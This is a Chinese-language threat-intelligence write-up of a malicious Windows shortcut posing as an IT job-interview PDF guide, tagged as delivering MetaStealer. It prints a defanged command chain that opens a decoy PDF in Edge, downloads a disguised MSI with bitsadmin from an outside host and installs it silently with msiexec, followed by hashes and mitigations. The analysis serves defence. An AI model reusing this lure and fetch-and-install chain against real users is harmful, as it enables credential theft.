# [sample] Windows_202607_MetaStealer_ITJobInterview_DualAction_MsEdge_LNK_c0b2ad27（2026-07-15 IT 面试指南双动作快捷方式 IT-Job-Interview-Preparation-Guide.pdf.lnk：Edge 弹真 PDF 诱饵与后台 MSI 静默安装实样）

* **攻击类型**：其他用户行为诱骗 · 双扩展名 LNK 快捷方式伪装、前台诱饵 PDF 展示与后台静默下载安装（Initial Access / Execution / Defense Evasion）
* **活跃时间与地区**：2026-07-15 首次捕获（MalwareBazaar 归档，标签 `lnk, metastealer`） · 面向 IT 求职者与软件开发人群；具体受害人数、地域分布与涉案金额未披露
* **涉事软件与样本**：原始交付文件名 `IT-Job-Interview-Preparation-Guide.pdf.lnk`（Windows ShellLink 二进制快捷方式，体积 `2,092` 字节） · 恶意家族标注 `MetaStealer`（`MetaStealer-JobLure-LNK`；注：本地 `.lnk` 字符串仅直接证实下载与静默安装链，家族归属源于情报标注） · 图标伪装：`C:\Program Files (x86)\Microsoft\Edge\Application\msedge[.]exe`（`IconIndex=11`） · 前台诱饵 PDF 地址（已去活）：`hxxps://slot-send[.]pro/IT-Job-Interview-Preparation-Guide[.]pdf` · 后台伪装载荷地址与落地文件（已去活）：`hxxps://slot-send[.]pro/file/setup[.]pdf` -> `%PUBLIC%\hkdpy7hf[.]0ev` · 内嵌构建主机 SID：`S-1-5-21-3586622860-4293351538-3646477435-1000` · 样本 SHA-256：`c0b2ad27cbc88b9f9879923572ef88eefc509d69170fba16589ff382da463933`（加密归档 ZIP SHA-256：`eaf725168b3e7363826d532b6e9e842fcd3a977c8f78ab3b53d503f30570cfc1`，体积 `951` 字节） · 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/MetaStealer-JobLure-LNK_c0b2ad27cbc8_c0b2ad27cbc88b9f9879923572ef88eefc509d69170fba16589ff382da463933.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/MetaStealer-JobLure-LNK_c0b2ad27cbc88b9f.lnk`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：IT 面试指南双扩展名快捷方式投递与 Edge PDF 图标掩护

* **行为序列与强迫交互**：
  1. 攻击者围绕 IT 求职面试备考主题，向开发者与求职人群投递双扩展名快捷方式 `IT-Job-Interview-Preparation-Guide.pdf.lnk`（`2,092` 字节；原档案记载以压缩包附件投递）。
  2. ShellLink 内部将 `ShowCommand` 设为 `7`（最小化且不激活命令行窗口）、`IconIndex` 设为 `11`，并将 `IconLocation` 指向本机 `msedge[.]exe`，配合 Windows 默认隐藏 `.lnk` 扩展名制造正常 PDF 文档图标假象。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（本地 `.lnk` 的 `NameString` 描述字段未设置，亦不含假密码框或前端 UI 表单）。

#### 阶段 2：双击通过相对路径 `cmd.exe` 前台弹出远端真 PDF 诱饵

* **行为序列与强迫交互**：
  1. 受害者双击快捷方式后，LNK 通过 `RelativePath` 指向 `..\..\..\WINDOWS\system32\cmd[.]exe`（工作目录 `C:\Windows\System32`）启动命令行。
  2. 命令链优先调用系统 Edge 浏览器访问远端地址 `hxxps://slot-send[.]pro/IT-Job-Interview-Preparation-Guide[.]pdf`，在前台向求职者展示面试指南 PDF 画面以消除疑虑。
* **真实诱骗原话 / 界面文案**：原文未披露远端 `IT-Job-Interview-Preparation-Guide.pdf` 正文具体展示文案。

#### 阶段 3：后台 `bitsadmin` 拉取伪装 `.pdf` 并经 `msiexec /qn` 静默安装

* **行为序列与强迫交互**：
  1. 在前台展示诱饵 PDF 的同时，同串命令调用 Windows 自带传输工具 `bitsadmin` 从同一域名下载 `hxxps://slot-send[.]pro/file/setup[.]pdf`，故意改用随机非典型后缀落地至 `%PUBLIC%\hkdpy7hf[.]0ev`。
  2. 随后命令立即调用 `msiexec /i` 配合 `/qn`（无界面静默安装）参数执行该落地安装包并自动退出命令行。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：下游凭据窃密与静态分析边界

* **行为序列与强迫交互**：
  1. 依据 MalwareBazaar 情报归属标签（`lnk, metastealer`），静默安装的二阶段 MSI 包负责部署 `MetaStealer` 信息窃取载荷，收集开发者浏览器凭据、Cookie 及敏感本地密钥。
  2. 静态边界说明：本地 `2,092` 字节 `.lnk` 已完整证实“前台 PDF 诱饵展示—后台下载—无界面静默安装”执行链，但远端 `setup[.]pdf` 安装包主体及家族 C2 配置未包含于单包实样内。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **ShellLink 结构与同站双轨命令行脱敏锚点（提取自本地实样 `c0b2ad27...lnk`）**：
  * 样本魔数 `4c00000001140200`（`LinkFlags=0x000040f9`），其 `RelativePath`、`Arguments` 与 `IconLocation` 字段如下（URL 已去活，以下仅展示结构化脱敏摘要）：
```text
Header/Icon  : ShowCommand=7 (SW_SHOWMINNOACTIVE) | IconIndex=11 | IconLocation=...msedge[.]exe
RelativePath : ..\..\..\WINDOWS\system32\cmd[.]exe | WorkingDir: C:\Windows\System32
Track SID    : S-1-5-21-3586622860-4293351538-3646477435-1000
Step 1 (诱饵): start msedge "hxxps://slot-send[.]pro/IT-Job-Interview-Preparation-Guide[.]pdf"
Step 2 (下载): bitsadmin /transfer dl -> "hxxps://slot-send[.]pro/file/setup[.]pdf" => "%PUBLIC%\hkdpy7hf[.]0ev"
Step 3 (安装): msiexec /i "%PUBLIC%\hkdpy7hf[.]0ev" /qn
```
* **混淆对抗架构与防御缓解**：
  * **架构原理（初始访问 / 执行 / 防御规避）**：借助 Edge PDF 图标与最小化终端属性降低首次点击警惕，并在同一命令行同步打开远端合法格式 PDF 掩护 `bitsadmin` + `msiexec /qn` 静默安装链路。
  * **防御缓解措施**：邮件与压缩包边界阻断外源 `.lnk` 投递；针对指向相对路径 `cmd.exe` 且同一命令行串联浏览器打开 URL、系统下载工具（`bitsadmin`）及 `/qn` 静默安装参数的行为链实施静态与运行时拦截。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇依据原样本归档记录及本地落盘实样静态核验整理）。
* **真实下载样本**：
  * **MalwareBazaar 样本归档**：[https://bazaar.abuse.ch/sample/c0b2ad27cbc88b9f9879923572ef88eefc509d69170fba16589ff382da463933/](https://bazaar.abuse.ch/sample/c0b2ad27cbc88b9f9879923572ef88eefc509d69170fba16589ff382da463933/)
  * **完整 SHA-256**：`c0b2ad27cbc88b9f9879923572ef88eefc509d69170fba16589ff382da463933`（`2,092` 字节；加密归档 ZIP SHA-256：`eaf725168b3e7363826d532b6e9e842fcd3a977c8f78ab3b53d503f30570cfc1`，体积 `951` 字节）
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/MetaStealer-JobLure-LNK_c0b2ad27cbc8_c0b2ad27cbc88b9f9879923572ef88eefc509d69170fba16589ff382da463933.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/MetaStealer-JobLure-LNK_c0b2ad27cbc88b9f.lnk`
  * **关联本地历史归档路径**：`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\c0b2ad27cbc88b9f\c0b2ad27cbc88b9f9879923572ef88eefc509d69170fba16589ff382da463933.lnk`；`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\c0b2ad27cbc88b9f9879923572ef88eefc509d69170fba16589ff382da463933.zip`
